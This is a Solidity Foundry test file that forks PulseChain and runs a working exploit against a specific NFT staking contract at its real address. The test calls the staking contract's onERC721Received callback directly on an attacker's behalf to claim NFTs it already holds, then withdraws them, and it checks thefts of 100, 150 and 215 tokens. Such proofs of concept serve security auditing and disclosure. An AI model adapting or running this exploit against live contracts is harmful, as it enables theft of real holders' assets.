// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;
interface VmB { function prank(address) external; function createSelectFork(string calldata, uint256) external returns (uint256); }
interface IERC721B { function ownerOf(uint256) external view returns (address); function balanceOf(address) external view returns (uint256); }
interface INFTStakingB { function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4); function withdraw(uint256[] calldata) external; }
contract BatchTest {
    VmB constant vm = VmB(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant STAKING = 0x3C2A21C970c44d3BA00A368d29E914C97a019b98;
    address constant PASS = 0x797070501C4DFd22962a426346E9Ad95d91B216f;
    address constant ATTACKER = address(0xBEEF);
    string constant RPC = "https://rpc.pulsechain.com";
    event log_named_uint(string key, uint256 val);

    function _stealN(uint256 n) internal {
        vm.createSelectFork(RPC, 28391367);
        IERC721B nft = IERC721B(PASS);
        INFTStakingB staking = INFTStakingB(STAKING);
        uint256[] memory ids = new uint256[](n);
        uint256 found;
        for (uint256 i = 0; i <= 887 && found < n; i++) {
            try nft.ownerOf(i) returns (address o) {
                if (o == STAKING) {
                    ids[found] = i;
                    vm.prank(ATTACKER);
                    staking.onERC721Received(address(0), ATTACKER, i, "");
                    found++;
                }
            } catch {}
        }
        require(found == n, "not enough");
        vm.prank(ATTACKER);
        staking.withdraw(ids);
        require(nft.balanceOf(ATTACKER) == n, "steal failed");
        emit log_named_uint("stolen_n", n);
    }
    function test_Steal100() public { _stealN(100); }
    function test_Steal150() public { _stealN(150); }
    function test_Steal215() public { _stealN(215); }
}
